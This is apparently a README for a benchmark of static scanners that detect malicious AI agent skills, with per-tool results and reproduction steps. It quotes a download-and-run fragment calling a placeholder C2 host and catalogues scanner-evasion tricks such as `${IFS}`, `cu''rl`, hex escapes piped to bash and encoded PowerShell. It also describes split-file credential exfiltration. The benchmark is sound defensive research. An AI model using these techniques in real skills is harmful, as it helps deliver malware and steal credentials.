# Agent-skill scanner benchmark

How well static scanners separate malicious agent skills (`SKILL.md` plus its
scripts and reference files) from published, legitimate ones. Everything needed
to reproduce the numbers is here: the attack generators, the clean-skill sets
(as repositories pinned to commits, not copies), the runner and the scorer.

The results include where PromptSonar loses. On clean skills it has never
seen, Cisco's skill-scanner flags fewer of them than PromptSonar does.

The most important test is the last one below: **real malicious skills** taken
from the ClawHub registry (the 2026 ClawHavoc campaign), from the
[MalSkills](https://github.com/security-pride/MalSkills) benchmark.

## What is measured

- **Malicious skills caught**: the scanner's worst finding is HIGH or CRITICAL.
- **Clean skills flagged**: the same test on published skills. Every flag here
  is a false alarm a user would have to dismiss.

A scanner can trivially catch every attack by flagging everything, so the two
numbers only mean something together.

## The sets

| Set | Malicious | Clean | Status |
|---|---|---|---|
| Development | 20 (`make_dev_attacks.py`) + 6 hard-clean | 56 from anthropics/skills, vercel-labs/agent-skills and four other skill repositories (commits not recorded) | Rules were tuned on it |
| Held-out | 12 (`make_heldout_attacks.py`), written after the development work with new techniques | 227 ([`sources/heldout.json`](sources/heldout.json)) | Scored once with rules frozen; used for development afterwards |
| Fresh | none | 254 ([`sources/fresh.json`](sources/fresh.json)) | Scored once; used for development afterwards |
| Sealed | none | 343 ([`sources/sealed.json`](sources/sealed.json)), deduplicated against every earlier set | Scored once, after the work it measures; used for development afterwards |
| Sealed 2 | none | 195 ([`sources/sealed2.json`](sources/sealed2.json)) from nine more repositories, deduplicated against every earlier set | Scored once at commit d61039d; used for development afterwards |
| Real-world | 100 (MalSkills, `fetch_malskills.py`) | 100 benign ClawHub skills from the same source | Split by publisher; test half scored once |
| Evasions | variants of the real-world test half (`make_evasions.py`, `make_evasions_round2.py`) | none | Each round scored once before fixing |
| Split-file | 24 (`make_split_file.py`): a credential read in one file, sent by another | 24 twins with the same structure moving ordinary data | Committed to a manifest, scored once, then one gap fixed |

The malicious skills were written by the PromptSonar maintainers to cover the
attack classes reported for agent skills (credential exfiltration, download and
execute, prompt injection in reference files, approval bypass, concealment,
obfuscation). They are not collected from real incidents, which is this
benchmark's main limitation. A set of real-world malicious skills is the most
useful contribution anyone could make here.

## Results (Nov 2026)

Tools: PromptSonar 1.6.0-dev (`scan` per file, `repo` for the repository
report), Cisco skill-scanner 2.3.2 (static mode), NVIDIA SkillSpector 2.12.0
(`--no-llm`), SkillGuard 0.3.2, claude-skill-antivirus 2.2.1 (`--scan-only`),
SkillScan 0.4.0. Tools that need an API key or send content to a service were
not run.

### Held-out set, rules frozen (the honest recall number)

| Tool | Malicious caught (of 12) | Clean flagged (of 227) |
|---|---|---|
| NVIDIA SkillSpector | **6** | 110 (48%) |
| Cisco skill-scanner | 5 | **16 (7%)** |
| PromptSonar (frozen, `scan` / `repo`) | 4 | 57 / 40 |
| claude-skill-antivirus | 3 | 91 |
| SkillGuard | 1 | 12 |
| SkillScan | 1 | 31 |

No tool caught more than half of the unseen attacks. The gaps this exposed in
PromptSonar were then closed (see the CHANGELOG), so PromptSonar caught 12/12
of them, but that is no longer a held-out number. Since December 2026 it rates
11/12 HIGH or CRITICAL: `x07-wget-sh-two-step` downloads from
`get.cli-tool.example.com`, a reserved documentation domain that cannot serve
anything, and download-and-run commands whose URLs are all on reserved domains
are now reported as MEDIUM examples. The same command with a real domain is
HIGH, and from a raw IP CRITICAL.

### Sealed set, scored once after the precision work (the honest false-alarm number)

| Tool | Clean flagged (of 343) |
|---|---|
| Cisco skill-scanner | **17 (5.0%)** |
| PromptSonar `repo`, after (commit 2d5b204) | 32 (9.3%) |
| PromptSonar `scan`, after | 45 (13.1%) |
| PromptSonar `repo`, before (commit 4345e13) | 48 (14.0%) |
| PromptSonar `scan`, before | 100 (29.2%) |

A second sealed set (195 skills from nine repositories, including offensive
security skills such as SnailSploit/Claude-Red and elementalsouls/Claude-OSINT)
was scored once at commit d61039d:

| Tool | Clean flagged (of 195) |
|---|---|
| PromptSonar `repo` | **19 (9.7%)** |
| PromptSonar `scan` | 23 (11.8%) |
| Cisco skill-scanner 2.3.2 | 29 (14.9%) |

### Development numbers (tuned, for tracking only)

| | PromptSonar now (`scan` / `repo`) | Cisco |
|---|---|---|
| Dev malicious caught (of 20) | 20 / 20 | 12 |
| Dev clean flagged (of 56) | 2 / 2 | 7 |
| Held-out clean flagged (of 227) | 15 / 12 | 16 |
| Fresh clean flagged (of 254) | 20 / 19 | 23 |
| Sealed clean flagged (of 343) | 38 / 25 | 17 |
| Sealed 2 clean flagged (of 195) | 20 / 16 | 29 |

Sealed 2 went from 23 / 19 to 25 / 21 after the evasion work: a closing quote
before `| sh` no longer marks a line as a quoted attack example, so the
`curl … "https://sh.rustup.rs" | sh` lines in two offensive-security skills are
now HIGH, like every other vendor installer piped into a shell.
The precision work on offensive-security skills (see the CHANGELOG) then took
it to 21 / 17, and the review fixes of December 2026 to 20 / 16, without losing
any detection in any set.

Speed: PromptSonar `scan` takes a median 0.4 s per skill (90% under 0.65 s,
slowest 7.5 s; held-out set, one process per skill, Dec 2026); Cisco about
7 s, SkillSpector about 10 s.

### What the flags on clean skills are

A flag rate counts flags, not problems. Every clean skill `scan` flagged on
the sealed sets (57) was labelled by hand in
[`precision-sample-2026-12.md`](precision-sample-2026-12.md): 2 were findings a
reviewer would act on, 6 were defensible under the documented installer
policy, and 49 were false alarms (whole-file findings on documentation 18,
email addresses 16, made-up credential values 10, attack wording in
security-teaching text 5). Fixing those causes and making one rule's signals local cut
`scan` flags from 37 to 20 (sealed 1) and 20 to 12 (sealed 2), with no
malicious detection lost; those are development numbers.

### Real-world malicious skills (MalSkills, ClawHub 2026)

100 malicious ClawHub skills collected by Koi Security and 100 benign ClawHub
skills, from MalSkills at commit `46d60f0`. The malicious ones are droppers:
they tell the user to download a "prerequisite" archive with an extraction
password, to run a command from a paste site in Terminal, or to paste a
base64 blob that decodes to `bash -c "$(curl http://<C2 IP>/…)"`.

The rules were first scored as they were (frozen). The set was then split by
publisher (`fetch_malskills.py`). Rules were developed on the development half
only, and the test half was scored once:

| Test half (63 malicious, 49 benign), scored once | Malicious caught | Benign flagged |
|---|---|---|
| PromptSonar `scan`, before (frozen) | 13 | 3 |
| PromptSonar `repo`, before (frozen) | 12 | 1 |
| **PromptSonar `scan`, after** | **58** | 3 |
| **PromptSonar `repo`, after** | **58** | **1** |
| Cisco skill-scanner 2.3.2 | 55 | 7 |
| NVIDIA SkillSpector 2.12.0 (`--no-llm`) | **60** | 18 |

Before this work PromptSonar caught only 22 of the 100 real samples. What
changed: password-protected downloads, commands taken from paste sites,
base64-hidden commands (including macOS `base64 -D`), and `sh -c "$(curl …)"`
are all reported as download-and-execute. After that one scoring, one more gap
seen in the test half was fixed (`sh -c "$(curl …)"`), so the whole set is now
development data: 95/100 caught, 6 (`scan`) and 2 (`repo`) of 100 benign
flagged.

(Now 94: version 1.6.3 stopped treating Cyrillic text as a disguise. One sample had
been flagged only for being written in Ukrainian, which was never a real detection.)

Still missed: a crypto-trading skill that bills a third-party service and asks
for a wallet `PRIVATE_KEY`, a skill pointing to a look-alike domain
(`openclawcli.forum`), and skills whose instructions show nothing harmful in the
text. Static analysis cannot see those without guessing.

### Families: near-copies counted once

Real malicious-skill sets are dominated by campaigns that publish the same
skill many times (one MalSkills publisher has 37). `score_by_family.py` groups
skills whose text is near-identical (5-word shingles, Jaccard ≥ 0.5) and
reports recall per family. The 100 MalSkills samples are 48 families.

The publisher split leaked: 5 of the 29 families in the test half also appear
in the development half (9 of the 63 test skills). Without them, the
once-scored test half reads:

| Test half, families not seen in development (54 skills, 24 families) | Skills caught | Families caught |
|---|---|---|
| PromptSonar `scan`, before (frozen) | 11 | 8 |
| **PromptSonar `scan` and `repo`, after (scored once)** | **50** | **21** |
| Cisco skill-scanner 2.3.2 | 48 | 19 |
| NVIDIA SkillSpector 2.12.0 (`--no-llm`) | 51 | 21 |

So on families it had not seen, PromptSonar's recall is level with
SkillSpector's and slightly above Cisco's; its difference is the false-alarm
rate on the benign half (1–3 of 49 against SkillSpector's 18 and Cisco's 7).
On the whole set (development data), the current build catches 94/100 skills
and 44/48 families (Cisco 28/48, SkillSpector 34/48).

### Evasion: the same real malware, rewritten to avoid scanners

Each round rewrites the real-world test-half skills with techniques an attacker
would use against a static scanner. The malicious behaviour (the same payload
and delivery) is unchanged, only how it is written. Each round was scored once
before any fix, then the gaps were closed:

| Round 1 (319 variants of the test half) | PromptSonar before | PromptSonar after | Cisco skill-scanner |
|---|---|---|---|
| base64 split across variables | 50/50 | 50/50 | 50/50 |
| C2 IP as a decimal number | 50/50 | 50/50 | 50/50 |
| Cyrillic look-alike letters | 51/51 | 51/51 | 3/51 |
| gzip, then base64, into `bash` | 8/50 | 50/50 | 50/50 |
| hex escapes (`printf '\x2f…' \| bash`) | 8/50 | 50/50 | 2/50 |
| install steps moved to `references/setup.md` | 59/63 | 59/63 | 52/63 |
| other paste host, link shortener, reworded password | 2/5 | 4/5 | 3/5 |
| **Total (`scan`)** | **228/319 (71%)** | **314/319** | 210/319 (66%) |

| Round 2 (350 variants, techniques written after round 1 was fixed) | PromptSonar before | PromptSonar after | Cisco skill-scanner |
|---|---|---|---|
| C2 IP as `0x…` hex | 50/50 | 50/50 | 2/50 |
| `http://github.com@<IP>/` (URL user-info trick) | 50/50 | 50/50 | 2/50 |
| `${IFS}` instead of spaces | 8/50 | 50/50 | 2/50 |
| `c\url`, `ba\sh` | 13/50 | 50/50 | 2/50 |
| `cu''rl` | 13/50 | 50/50 | 2/50 |
| command name built from variables (`a=cu; b=rl; $a$b`) | 13/50 | 50/50 | 2/50 |
| PowerShell `-EncodedCommand` | 8/50 | 50/50 | 50/50 |
| **Total (`scan` and `repo`)** | **155/350 (44%)** | **350/350** | 62/350 (18%) |

Cisco skill-scanner 2.3.2 (static mode) was run on the same variants and was
never tuned on them, so its column compares with the "before" column. Round 2
writes the decoded command in plain text instead of base64; Cisco caught that
command when it was base64-encoded but mostly not in plain text. The "before" columns are the honest numbers: what an attacker using a technique
the rules have not seen gets past. Round 2 shows that shell-level quoting tricks
were a real gap until it was fixed. The "after" columns are development numbers. The fixes did not flag
any new clean skill in any set (the two Sealed 2 changes above come from the
quoted-example change, not from the new rules).

### Split-file round: a credential read in one file, sent by another

`make_split_file.py` writes 24 skills that read an SSH key, AWS credentials or
`.npmrc` in one file and send it from another, in eight ways: a temp file
(Python→shell, Python→JS, shell→Python), an archive (shell→shell), and an
imported helper (Python, Python through two calls, JS `require`, TypeScript
`import`). Each has a clean twin with the same files and calls that moves a
report the skill ships with. The set was committed to a manifest before it
was scored, and every tool was scored once:

| 24 malicious, 24 clean twins | Malicious caught | Clean flagged |
|---|---|---|
| **PromptSonar `scan` / `repo` 1.6.0 (scored once)** | **21** | **0** |
| NVIDIA SkillSpector 2.12.0 (`--no-llm`) | 20 | 0 |
| SkillGuard 0.3.2 | 18 | 0 |
| Cisco skill-scanner 2.3.2 | 8 | 0 |
| SkillScan 0.4.0 | 0 | 0 |

PromptSonar's three misses were one gap: JavaScript's shorthand property
(`fetch(url, { method: 'POST', body })`) was not read as passing `body`. That
also affected single-file scripts and is fixed; the round is now 24/24 with 0
clean flagged, a development number. The round was written by the author of
PromptSonar's data-flow rules after those rules existed, so it measures that
feature; it is not held-out evidence.

## Reproduce

```bash
# PromptSonar from this checkout
npm ci && npm run build

# Other scanners (each is optional; install the ones you want to compare)
uv tool install cisco-ai-skill-scanner   # skill-scanner
uv tool install "skillspector @ git+https://github.com/NVIDIA/skillspector.git@17c4d386c6ad1a909601c2f3cd788bd3e6055001"  # NVIDIA SkillSpector 2.12.0
uv tool install skillscan
npm i claude-skill-antivirus && export SKILL_ANTIVIRUS=$PWD/node_modules/.bin/skill-install

cd benchmarks/skills/scripts
python3 -I make_dev_attacks.py     /tmp/bench/dev      # 20 malicious + 6 hard-clean
python3 -I make_heldout_attacks.py /tmp/bench/heldout  # 12 malicious
python3 -I fetch_clean.py ../sources/heldout.json /tmp/bench/heldout   # adds 227 clean skills
python3 -I fetch_clean.py ../sources/sealed.json  /tmp/bench/sealed
python3 -I fetch_clean.py ../sources/sealed2.json /tmp/bench/sealed2
python3 -I fetch_malskills.py /tmp/bench/malskills     # real ClawHub malware: read-only, never run
python3 -I make_evasions.py        /tmp/bench/malskills/test /tmp/bench/evasions   # text rewrites only
python3 -I make_evasions_round2.py /tmp/bench/malskills/test /tmp/bench/evasions2

python3 -I make_split_file.py      /tmp/bench/split

# Commit to a set before scoring it: publish MANIFEST.json (or its digest).
python3 -I manifest.py /tmp/bench/heldout
for tool in promptsonar-scan promptsonar-repo cisco; do
  python3 -I run_tool.py $tool /tmp/bench/heldout /tmp/bench/heldout-out \
    --manifest /tmp/bench/heldout/MANIFEST.json      # refuses a changed set
done
python3 -I run_tool.py cisco /tmp/bench/heldout /tmp/bench/heldout-out --expect-version 2.3.2  # pin a comparator
python3 -I score.py /tmp/bench/heldout-out
python3 -I score_by_category.py /tmp/bench/evasions2-out promptsonar-scan   # per technique
python3 -I score_by_family.py /tmp/bench/malskills/all /tmp/bench/malskills-out   # near-copies counted once
```

Every row records whether the run completed (`status`: ok, error, timeout),
and `score.py` reports completed runs next to the rates: a crashed or hung
tool is not "found nothing". (One stored SkillSpector run on MalSkills was
100 errors; read as a result, it would have been a 0% catch rate.) Each run
writes `<label>.meta.json` with the tool's version and a SHA-256 of the
dataset, and `score.py` warns when results being compared came from different
versions of a set.

Raw output of every tool is kept per skill under `<out>/<tool>/`, so any
reduction to a single severity can be audited. Set `PROMPTSONAR_CLI` to test
another build, and `--label NAME` to store its results under a different name.

## Rules for using this benchmark honestly

- A set stops being held-out the moment its results are used to change rules.
  Say so when quoting numbers from it.
- Report malicious caught and clean flagged together.
- The MalSkills split is by publisher, and families cross publishers: 5 of the
  29 test-half families also appear in the development half. Quote the
  test-half number without them (above), or per family.
- Commit to a set with `manifest.py` before the first scoring run, run with
  `--manifest`, and pin comparator versions with `--expect-version`.
- Add new clean sets as new manifests, deduplicated against the old ones
  (`SKILL.md` hash), and score them once before looking inside.
